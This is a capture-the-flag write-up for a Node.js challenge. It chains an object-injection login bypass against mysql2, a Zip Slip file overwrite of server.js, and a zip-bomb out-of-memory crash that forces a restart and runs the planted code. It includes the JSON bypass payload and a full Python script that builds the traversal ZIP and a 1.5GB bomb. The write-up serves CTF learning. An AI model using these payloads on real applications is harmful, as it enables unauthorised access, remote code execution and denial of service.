# Writeup: Peppermint Route

This writeup details the solution for the "Peppermint Route" CTF challenge. The challenge involves a Node.js web application with two main vulnerabilities: an authentication bypass via object injection and Remote Code Execution (RCE) via a "Zip Slip" vulnerability combined with a Denial of Service (DoS) to trigger a server restart.

## 1. Authentication Bypass

The first step is to log in as an administrator. The application uses a MySQL database and the `mysql2` library.

### Vulnerability Analysis
In `controllers/authController.js`, the login logic uses a parameterized query:

```javascript
const results = await query(
    'SELECT * FROM users WHERE username = ? AND password = ?',
    [username, password]
);
```

The application fails to strictly validate that `username` and `password` are strings. By sending a crafted JSON body where `username` and `password` are objects, we can abuse the way the database driver handles these parameters.

### Exploit
Sending the following JSON payload creates a condition that evaluates to true or bypasses the strict string matching:

```json
{
    "username": { "username": "1" },
    "password": { "password": "1" }
}
```

This allows logging in as the first user in the database, which is the administrator.

---

## 2. Remote Code Execution (RCE) Chain

Once logged in as admin, we have access to the "Recipient Management" and file upload features. The goal is to read the flag from `/root/flag.txt` (or execute `/readflag`).

### Vulnerability: Zip Slip
The application allows administrators to upload ZIP files (`adminController.js`). These ZIP files are extracted using a custom `ZipParser` class located in `utils/zipParser.js`.

The exploit lies in the `extractAll` method:

```javascript
// utils/zipParser.js
const fullPath = path.join(destDir, entry.fileName);
```

Although the code checks if the path depth is too deep, it **fails to check for directory traversal characters** (`../`) in the filename. This is a classic **Zip Slip** vulnerability. If a ZIP entry is named `../../../server.js`, `path.join` will resolve it to the application root, overwriting the running `server.js` file.

### Vulnerability: Server Restart (DoS)
Overwriting `server.js` does not immediately change the running application code because Node.js caches the loaded module. The server needs to restart to pick up the changes.

The application runs in a container (likely Docker) with a restart policy. Using `fs.readFileSync` and `zlib` to handle ZIP files, we can trigger an **Out-Of-Memory (OOM)** crash.

The exploit script creates a "crash zip" containing a huge compressed file (1.5GB of zeros). When the server attempts to process this file:
1. `fs.readFileSync` reads the compressed data.
2. `zlib.inflateRawSync` attempts to decompress it into a single buffer.
3. The process runs out of memory (OOM), and the kernel kills it.
4. The container manager automatically restarts the application.
5. On restart, the *new* (overwritten) `server.js` is executed.

---

## 3. The Exploit Script

The provided python script automates this chain. It generates two zip files: `exploit.zip` (containing the malicious server code via Zip Slip) and `crash.zip` (to trigger the restart).

```python
import zipfile
import io

def create_exploit_zip():
    server_code = """
const express = require('express');
const { execSync } = require('child_process');
const app = express();
const port = 3000;
app.use(express.static('public'));
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.get('/', (req, res) => res.send('pwnd'));
app.get('/flag', (req, res) => {
    try {
        const flag = execSync('/readflag').toString();
        res.send(flag);
    } catch (e) {
        res.status(500).send(e.toString());
    }
});
app.listen(port, () => {
    console.log(`listening on port ${port}`);
});
"""
    
    zip_buffer = io.BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr('../../../server.js', server_code)
    
    with open('exploit.zip', 'wb') as f:
        f.write(zip_buffer.getvalue())
    print("Created exploit.zip")

def create_crash_zip():
    target_size = (1024 * 1024 * 1024) + (500 * 1024 * 1024) # 1.5GB
    data = b'0' * target_size
    zip_buffer = io.BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
        zf.writestr('bomb.txt', data)
        
    with open('crash.zip', 'wb') as f:
        f.write(zip_buffer.getvalue())
    print("Created crash.zip")

if __name__ == '__main__':
    create_exploit_zip()
    create_crash_zip()
```

### Steps to Solve
1.  **Login**: Use the Auth Bypass JSON payload from Section 1.
2.  **Generate Zips**: Run the python script above to create `exploit.zip` and `crash.zip`.
3.  **Upload Exploit**: Upload `exploit.zip` via the Admin Dashboard. This overwrites the server code on disk.
4.  **Upload Crash**: Upload `crash.zip`. The server crashes and restarts.
5.  **Get Flag**: Access the `/flag` endpoint to execute `/readflag` and retrieve the flag.
